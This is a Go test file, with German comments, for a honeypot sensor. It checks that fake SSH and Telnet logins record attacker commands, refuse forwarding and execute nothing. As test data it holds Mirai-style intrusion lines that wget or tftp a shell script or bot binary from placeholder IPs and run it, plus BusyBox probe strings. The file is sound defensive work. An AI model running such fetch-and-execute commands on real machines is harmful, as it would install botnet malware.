package honeypot

import (
	"bufio"
	"io"
	"strconv"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

// shellTestCreds sucht ein Passwort, das am Sensor fuer user gelingt (ok) bzw. nicht gelingt.
func shellTestCreds(t *testing.T, s *Sensor, user string, ok bool) string {
	t.Helper()
	for i := 0; i < 200; i++ {
		if pw := "pw" + strconv.Itoa(i); s.shellAccept(user, pw) == ok {
			return pw
		}
	}
	t.Fatal("kein passendes Passwort gefunden")
	return ""
}

func shellTestDial(t *testing.T, port int, user, pass string) (*ssh.Client, error) {
	t.Helper()
	c, err := ssh.Dial("tcp", sensorAddrOf(port), &ssh.ClientConfig{User: user, Auth: []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), ClientVersion: "SSH-2.0-TestBot_1.0", Timeout: 5 * time.Second})
	if err == nil {
		t.Cleanup(func() { c.Close() })
	}
	return c, err
}

// SSH mit „Befehle annehmen“: ein Teil der Zugangsdaten gelingt, exec wird erfasst (Adresse notiert), Weiterleitung
// abgelehnt. Nichts wird ausgefuehrt.
func TestSensorSSHCommands(t *testing.T) {
	p := sensorFreePort(t)
	s, rec := sensorStart(t, Config{Services: []Service{{SvcSSH, p, ""}}, Commands: true, Seed: "shell-test"})
	good, bad := shellTestCreds(t, s, "root", true), shellTestCreds(t, s, "root", false)

	if _, err := shellTestDial(t, p, "root", bad); err == nil {
		t.Fatal("abgelehntes Passwort angenommen")
	}
	c, err := shellTestDial(t, p, "root", good)
	if err != nil {
		t.Fatal(err)
	}
	e := rec.wait(t, func(e Event) bool { return e.Kind == KindSSHBrute && e.Password == good })
	if e.Detail != "accepted" || e.Username != "root" {
		t.Fatalf("Login: %+v", e)
	}
	// Weiterleitung: abgelehnt, Ziel notiert
	if conn, err := c.Dial("tcp", "example.org:25"); err == nil {
		conn.Close()
		t.Fatal("direct-tcpip erlaubt")
	}
	e = rec.wait(t, sensorKind(KindProxyAbuse))
	if e.Detail != "ssh direct-tcpip example.org:25" || e.Username != "root" {
		t.Fatalf("direct-tcpip: %+v", e)
	}
	sess, err := c.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	const cmd = "cd /tmp; wget http://198.51.100.7/a.sh; sh a.sh"
	out, err := sess.Output(cmd)
	if err != nil || len(out) != 0 {
		t.Fatalf("exec: %q %v", out, err)
	}
	e = rec.wait(t, sensorKind(KindSSHExploit))
	if e.Detail != "exec,url=http://198.51.100.7/a.sh" || string(e.Payload) != cmd || e.Username != "root" || e.Client != "SSH-2.0-TestBot_1.0" {
		t.Fatalf("exec: %+v", e)
	}

	// Shell: Prompt, BusyBox-Pruefung, Zeilen werden erfasst
	c, err = shellTestDial(t, p, "root", good)
	if err != nil {
		t.Fatal(err)
	}
	sess, err = c.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	in, _ := sess.StdinPipe()
	outp, _ := sess.StdoutPipe()
	if err := sess.Shell(); err != nil {
		t.Fatal(err)
	}
	br := bufio.NewReader(outp)
	readUntil := func(want string) {
		t.Helper()
		var got strings.Builder
		for !strings.Contains(got.String(), want) {
			b, err := br.ReadByte()
			if err != nil {
				t.Fatalf("%q nicht erhalten (%v), bisher %q", want, err, got.String())
			}
			got.WriteByte(b)
		}
	}
	readUntil("# ")
	_, _ = io.WriteString(in, "/bin/busybox ECCHI\n")
	readUntil("ECCHI: applet not found\r\n# ")
	_, _ = io.WriteString(in, "exit\n")
	_ = sess.Wait()
	rec.wait(t, func(e Event) bool {
		return e.Kind == KindSSHExploit && e.Detail == "shell" && string(e.Payload) == "/bin/busybox ECCHI"
	})

	// Schalter aus: dieselben Zugangsdaten werden abgelehnt
	p2 := sensorFreePort(t)
	s2, _ := sensorStart(t, Config{Services: []Service{{SvcSSH, p2, ""}}, Seed: "shell-test"})
	if s2.shellAccept("root", good) {
		t.Fatal("shellAccept ohne Schalter")
	}
	if _, err := shellTestDial(t, p2, "root", good); err == nil {
		t.Fatal("Login ohne Schalter angenommen")
	}
}

// Telnet mit „Befehle annehmen“: nach der Anmeldung ein Prompt, Zeilen werden erfasst.
func TestSensorTelnetCommands(t *testing.T) {
	old := sensorTelDelay
	sensorTelDelay = 0
	t.Cleanup(func() { sensorTelDelay = old })
	p := sensorFreePort(t)
	s, rec := sensorStart(t, Config{Services: []Service{{SvcTelnet, p, ""}}, Commands: true, Seed: "shell-test"})
	good := shellTestCreds(t, s, "root", true)

	c := tdsTestDial(t, p)
	sensorReadUntil(t, c, "login: ")
	_, _ = io.WriteString(c, "root\r\n")
	sensorReadUntil(t, c, "Password: ")
	_, _ = io.WriteString(c, good+"\r\n")
	sensorReadUntil(t, c, "# ")
	_, _ = io.WriteString(c, "/bin/busybox MIRAI\r\n")
	sensorReadUntil(t, c, "MIRAI: applet not found\r\n# ")
	_, _ = io.WriteString(c, "cd /tmp || cd /var/run; tftp -g -r bot.arm 198.51.100.8; wget http://198.51.100.8/bot.sh\r\n")
	e := rec.wait(t, func(e Event) bool { return e.Kind == KindTelExploit && strings.Contains(e.Detail, "url=") })
	if e.Detail != "shell,url=http://198.51.100.8/bot.sh" || e.Username != "root" || !strings.HasPrefix(string(e.Payload), "cd /tmp") {
		t.Fatalf("%+v", e)
	}
	if rec.count(func(e Event) bool { return e.Kind == KindTelnetBrute && e.Detail == "accepted" }) != 1 {
		t.Fatal("Login-Ereignis fehlt")
	}

	for line, want := range map[string]string{"/bin/busybox ECCHI": "ECCHI: applet not found\r\n", "ls -la": "", "/bin/busybox wget http://x/y": ""} {
		if got := sensorShellAnswer(line); got != want {
			t.Errorf("%q: %q", line, got)
		}
	}
}
